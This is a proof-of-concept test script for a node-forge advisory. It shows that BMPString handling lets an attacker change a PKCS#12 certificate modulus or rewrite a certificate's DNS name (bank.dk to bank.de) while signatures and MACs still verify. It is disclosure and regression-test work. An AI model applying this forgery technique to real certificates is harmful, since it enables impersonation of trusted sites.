// Security Advisory PoC
//
// https://github.com/digitalbazaar/forge/security/advisories/GHSA-gf9w-p28v-g2cc
//
// Stephan Lipp (@sphl, Ada Logics), found with Anthropic's Claude
//
// Regression tests: tests/unit/pkcs12.js and tests/unit/x509.js.
//
// Run: node tests/pocs/ghsa-gf9w-p28v-g2cc.js

'use strict';
// node-forge: a BMPString where an OCTET STRING is required carries code units
// above 0xFF into the digest, which folds them into the neighbouring byte.
// usage: node poc.js [path to node-forge]. All keys are generated here.
// Last line: VULNERABLE (all three readers open), PARTLY VULNERABLE (the open
// ones are named), NOT VULNERABLE, or INCONCLUSIVE (a control or the test failed).
process.on('uncaughtException', e => {
  console.log(e); console.log('INCONCLUSIVE'); process.exit(2);
});
const crypto = require('crypto');
const lib = process.argv[2] || '../..';
const forge = require(lib);
const {asn1, pki, pkcs12} = forge;
const U = asn1.Class.UNIVERSAL, T = asn1.Type;
// every input goes through real bytes, as a file or request would
const toBytes = o => Buffer.from(asn1.toDer(o).getBytes(), 'binary');
const fromBytes = b => asn1.fromDer(b.toString('binary'));
const wide = (c, hi) => String.fromCharCode(hi << 8 | c.charCodeAt(0));
const flip = (c, x) => String.fromCharCode(c.charCodeAt(0) ^ x);
const sha384 = () => forge.md.sha384.create();
function keys() {
  const k = crypto.generateKeyPairSync('rsa', {modulusLength: 3072});
  const priv = pki.privateKeyFromPem(k.privateKey.export({type: 'pkcs1', format: 'pem'}));
  return {priv, pub: pki.setRsaPublicKey(priv.n, priv.e), node: k.publicKey};
}
function cert(subject, pub, issuer, exts) {
  const c = pki.createCertificate();
  c.serialNumber = '01';
  c.validity.notBefore = new Date('2026-01-01T00:00:00Z');
  c.validity.notAfter = new Date('2036-01-01T00:00:00Z');
  c.setSubject(subject); c.setIssuer(issuer); c.publicKey = pub; c.setExtensions(exts);
  return c;
}
const ca = keys(), caName = [{name: 'commonName', value: 'Test CA'}];
const caCert = cert(caName, ca.pub, caName, [{name: 'basicConstraints', cA: true}]);
caCert.sign(ca.priv, sha384());
// toPkcs12Asn1 can write only a SHA-1 MAC. So each file is written without one,
// and its owner then adds an ordinary HMAC-SHA-384 macData over the real bytes.
const noMac = c => pkcs12.toPkcs12Asn1(null, c, null, {useMac: false, generateLocalKeyId: false});
function withMac(pfx, pw) {
  const salt = crypto.randomBytes(16).toString('binary'), count = 2000;
  const key = pkcs12.generateKey(pw, forge.util.createBuffer(salt), 3, count, 48, sha384());
  const mac = crypto.createHmac('sha384', Buffer.from(key.getBytes(), 'binary'))
    .update(pfx.value[1].value[1].value[0].value, 'binary').digest('binary');
  pfx.value[2] = asn1.create(U, T.SEQUENCE, true, [
    asn1.create(U, T.SEQUENCE, true, [
      asn1.create(U, T.SEQUENCE, true, [
        asn1.create(U, T.OID, false, asn1.oidToDer(pki.oids.sha384).getBytes()),
        asn1.create(U, T.NULL, false, '')]),
      asn1.create(U, T.OCTETSTRING, false, mac)]),
    asn1.create(U, T.OCTETSTRING, false, salt),
    asn1.create(U, T.INTEGER, false, asn1.integerToDer(count).getBytes())]);
  return toBytes(pfx);
}
const p12 = withMac(noMac(caCert), 'secret');
const macOid = asn1.derToOid(fromBytes(p12).value[2].value[0].value[0].value[0].value);
let version = '(unknown version)';
try { version = require(lib + '/package.json').version; } catch(e) { /* only for the next line */ }
console.log('node-forge ' + version + ', Node.js ' + process.version);
console.log('all keys RSA-' + ca.pub.n.bitLength() + ' (e=' + ca.pub.e.toString() +
  '), all signatures ' + pki.oids[caCert.signatureOid] + ', PKCS#12 MAC HMAC-' + pki.oids[macOid]);

// ---------- (1) PKCS#12 chunk ----------
function load(bytes, pw) {
  try {
    const c = pkcs12.pkcs12FromAsn1(fromBytes(bytes), pw)
      .getBags({bagType: pki.oids.certBag})[pki.oids.certBag][0].cert;
    return c.publicKey.n.equals(ca.pub.n) ? 'loaded, original modulus' : 'loaded, DIFFERENT modulus';
  } catch(e) { return 'refused (' + e.message + ')'; }
}
// Flip bit 0 of one modulus byte; with useBmp the next byte travels as a
// BMPString chunk whose high byte is 0x01. macData is not touched.
// pos 1: second byte of a 4-byte word, the high byte cancels the flip.
// pos 0: first byte of a word, the high byte is shifted out, no flip needed.
function edit(doFlip, useBmp, pos = 1) {
  const o = fromBytes(p12), holder = o.value[1].value[1];
  const s = holder.value[0].value;
  let i = s.indexOf(forge.util.hexToBytes(ca.pub.n.toString(16))) + 100;
  i += (4 - i % 4) % 4 + pos;
  holder.value[0] = asn1.create(U, T.OCTETSTRING, true, [
    asn1.create(U, T.OCTETSTRING, false, s.slice(0, i - 1) + flip(s[i - 1], doFlip ? 1 : 0)),
    useBmp ? asn1.create(U, T.BMPSTRING, false, wide(s[i], 1))
           : asn1.create(U, T.OCTETSTRING, false, s[i]),
    asn1.create(U, T.OCTETSTRING, false, s.slice(i + 1))]);
  return toBytes(o);
}
const p = {
  original: load(p12, 'secret'),
  chunkedUnedited: load(edit(false, false), 'secret'),
  editOctetChunks: load(edit(true, false), 'secret'),
  editBmpWrongPassword: load(edit(true, true), 'wrong'),
  editBmp: load(edit(true, true), 'secret'),
  editBmpHighByteOnly: load(edit(false, true, 0), 'secret')
};
for(const k in p) console.log('pkcs12', k + ':', p[k]);

// ---------- (2) CSR ----------
// Stand-in for a CA: every requested name must be a dNSName equal to bank.dk, and
// the only extension allowed is subjectAltName. Checked extensions are copied.
function issue(csrBytes) {
  const csr = pki.certificationRequestFromAsn1(fromBytes(csrBytes), true);
  if(!csr.verify()) throw new Error('bad CSR signature');
  const exts = csr.getAttribute({name: 'extensionRequest'}).extensions;
  for(const e of exts) {
    if(e.name !== 'subjectAltName' ||
      !e.altNames.every(n => n.type === 2 && n.value === 'bank.dk')) {
      throw new Error('policy: name not allowed');
    }
  }
  const c = cert(csr.subject.attributes, csr.publicKey, caName, exts);
  c.sign(ca.priv, sha384());
  return Buffer.from(asn1.toDer(pki.certificateToAsn1(c)).getBytes(), 'binary');
}
const req = keys();
function csr(cn, type, value) {
  const cri = asn1.create(U, T.SEQUENCE, true, [
    asn1.create(U, T.INTEGER, false, '\x00'),
    pki.distinguishedNameToAsn1({attributes: [{type: pki.oids.commonName, value: cn}]}),
    pki.publicKeyToAsn1(req.pub),
    asn1.create(asn1.Class.CONTEXT_SPECIFIC, 0, true, [
      asn1.create(U, T.SEQUENCE, true, [
        asn1.create(U, T.OID, false, asn1.oidToDer(pki.oids.extensionRequest).getBytes()),
        asn1.create(U, T.SET, true, [asn1.create(U, T.SEQUENCE, true, [
          asn1.create(U, T.SEQUENCE, true, [
            asn1.create(U, T.OID, false, asn1.oidToDer('2.5.29.17').getBytes()),
            asn1.create(U, type, false, value)])])])])])]);
  const sig = req.priv.sign(sha384().update(toBytes(cri).toString('binary')));
  return toBytes(asn1.create(U, T.SEQUENCE, true, [cri,
    asn1.create(U, T.SEQUENCE, true, [
      asn1.create(U, T.OID, false, asn1.oidToDer(pki.oids.sha384WithRSAEncryption).getBytes()),
      asn1.create(U, T.NULL, false, '')]),
    asn1.create(U, T.BITSTRING, false, '\x00' + sig)]));
}
const san = (a, tag2) => '\x30\x12\x82\x07' + a + tag2 + '\x07bank.dk';
// What the CA's signature covers, judged by Node.js: the certificate as
// issued, and the same bytes with the first bank.dk rewritten to bank.de.
function judge(csrBytes) {
  let der;
  try { der = issue(csrBytes); } catch(e) { return 'refused (' + e.message + ')'; }
  const alt = Buffer.from(der);
  alt[der.indexOf('bank.dk') + 6] = 0x65;
  const check = d => {
    const x = new crypto.X509Certificate(d);
    return x.verify(ca.node) ? 'valid for ' + x.subjectAltName : 'bad signature';
  };
  return 'as issued, ' + check(der) + '; rewritten, ' + check(alt);
}
// The wide unit must not start a 4-byte word of the TBSCertificate; one more
// character in the requester's common name moves it.
const plain = issue(csr('req', T.OCTETSTRING, san('bank.dk', '\x82')));
const cn = (plain.indexOf('bank.dk') + 7 - 4) % 4 === 0 ? 'req1' : 'req';
const c = {
  plainDk: judge(csr(cn, T.OCTETSTRING, san('bank.dk', '\x82'))),
  plainDe: judge(csr(cn, T.OCTETSTRING, san('bank.de', '\x82'))),
  bmp: judge(csr(cn, T.BMPSTRING, san('bank.dk', wide('\x82', 0x6b ^ 0x65))))
};
for(const k in c) console.log('csr', k + ':', c[k]);

// ---------- (3) PKCS#12 certificate bag value ----------
// The sender makes the file, with their own password and a valid MAC. All they
// need is a public CA certificate: here an intermediate signed by Test CA. The
// loader trusts Test CA alone. This test ends when the changed key is accepted;
// it does not look for or use a private key for the changed modulus.
const subPub = keys().pub;
const subCert = cert([{name: 'commonName', value: 'Test Sub CA'}], subPub, caName,
  [{name: 'basicConstraints', cA: true}]);
subCert.serialNumber = '02';
subCert.sign(ca.priv, sha384());
const subDer = toBytes(pki.certificateToAsn1(subCert)).toString('binary');
// Step 1: edit the modulus as in (1). The TBSCertificate starts at offset 4 of
// the DER, so the 4-byte words of the two line up. With hi = 1 one byte becomes
// a unit with high byte 0x01, and the digest still sees the bytes that Test CA
// signed: at pos 1 the high byte cancels the flip, at pos 0 it is shifted out.
function bagEdit(doFlip, hi, pos = 1) {
  let i = subDer.indexOf(forge.util.hexToBytes(subPub.n.toString(16))) + 100;
  i += (4 - i % 4) % 4 + pos;
  return subDer.slice(0, i - 1) + flip(subDer[i - 1], doFlip ? 1 : 0) +
    wide(subDer[i], hi) + subDer.slice(i + 1);
}
// Step 2: write a file with toPkcs12Asn1, put the certificate into its bag as
// the given type, and add the MAC for the sender's own password.
function senderFile(type, value) {
  const o = noMac(subCert);
  const authSafe = o.value[1].value[1].value[0], safe = asn1.fromDer(authSafe.value);
  const data = safe.value[0].value[1].value[0], bags = asn1.fromDer(data.value);
  bags.value[0].value[1].value[0].value[1].value[0] = asn1.create(U, type, false, value);
  data.value = asn1.toDer(bags).getBytes();
  authSafe.value = asn1.toDer(safe).getBytes();
  return withMac(o, 'sender');
}
// Step 3: load the file and verify its certificate against the trusted root.
function loadBag(bytes, pw) {
  let x, m;
  try {
    x = pkcs12.pkcs12FromAsn1(fromBytes(bytes), pw)
      .getBags({bagType: pki.oids.certBag})[pki.oids.certBag][0].cert;
    m = 'loaded, ' + (x.publicKey.n.equals(subPub.n) ? 'original' : 'DIFFERENT') + ' modulus';
  } catch(e) { return 'refused (' + e.message + ')'; }
  try {
    const store = pki.createCaStore([pki.certificateToPem(caCert)]);
    return m + (pki.verifyCertificateChain(store, [x]) === true ? ', chain accepted' : ', no result');
  } catch(e) { return m + ', chain refused (' + e.message + ')'; }
}
// Controls: editOctet and plainOctet hold the low bytes of editBmp and of
// editBmpHighByteOnly in an OCTET STRING; the wrong password shows that the MAC
// is checked.
const b = {
  plainOctet: loadBag(senderFile(T.OCTETSTRING, bagEdit(false, 0, 0)), 'sender'),
  editOctet: loadBag(senderFile(T.OCTETSTRING, bagEdit(true, 0)), 'sender'),
  editBmpWrongPassword: loadBag(senderFile(T.BMPSTRING, bagEdit(true, 1)), 'wrong'),
  editBmp: loadBag(senderFile(T.BMPSTRING, bagEdit(true, 1)), 'sender'),
  editBmpHighByteOnly: loadBag(senderFile(T.BMPSTRING, bagEdit(false, 1, 0)), 'sender')
};
for(const k in b) console.log('bag', k + ':', b[k]);

const controls = p.original === 'loaded, original modulus' &&
  p.chunkedUnedited === p.original && /^refused/.test(p.editOctetChunks) &&
  /^refused/.test(p.editBmpWrongPassword) &&
  c.plainDk === 'as issued, valid for DNS:bank.dk, DNS:bank.dk; rewritten, bad signature' &&
  /^refused/.test(c.plainDe) &&
  b.plainOctet === 'loaded, original modulus, chain accepted' &&
  /^loaded, DIFFERENT modulus, chain refused \(Certificate signature/.test(b.editOctet) &&
  /^refused \(PKCS#12 MAC/.test(b.editBmpWrongPassword);
if(!controls) { console.log('CONTROLS FAILED'); console.log('INCONCLUSIVE'); process.exit(2); }
const open = [
  /DIFFERENT/.test(p.editBmp + p.editBmpHighByteOnly) && 'chunk',
  /bank\.de/.test(c.bmp) && 'extension',
  /DIFFERENT modulus, chain accepted/.test(b.editBmp + b.editBmpHighByteOnly) && 'bag'
].filter(Boolean);
console.log(open.length === 3 ? 'VULNERABLE' :
  open.length ? 'PARTLY VULNERABLE (' + open.join(', ') + ')' : 'NOT VULNERABLE');
process.exit(open.length ? 1 : 0);
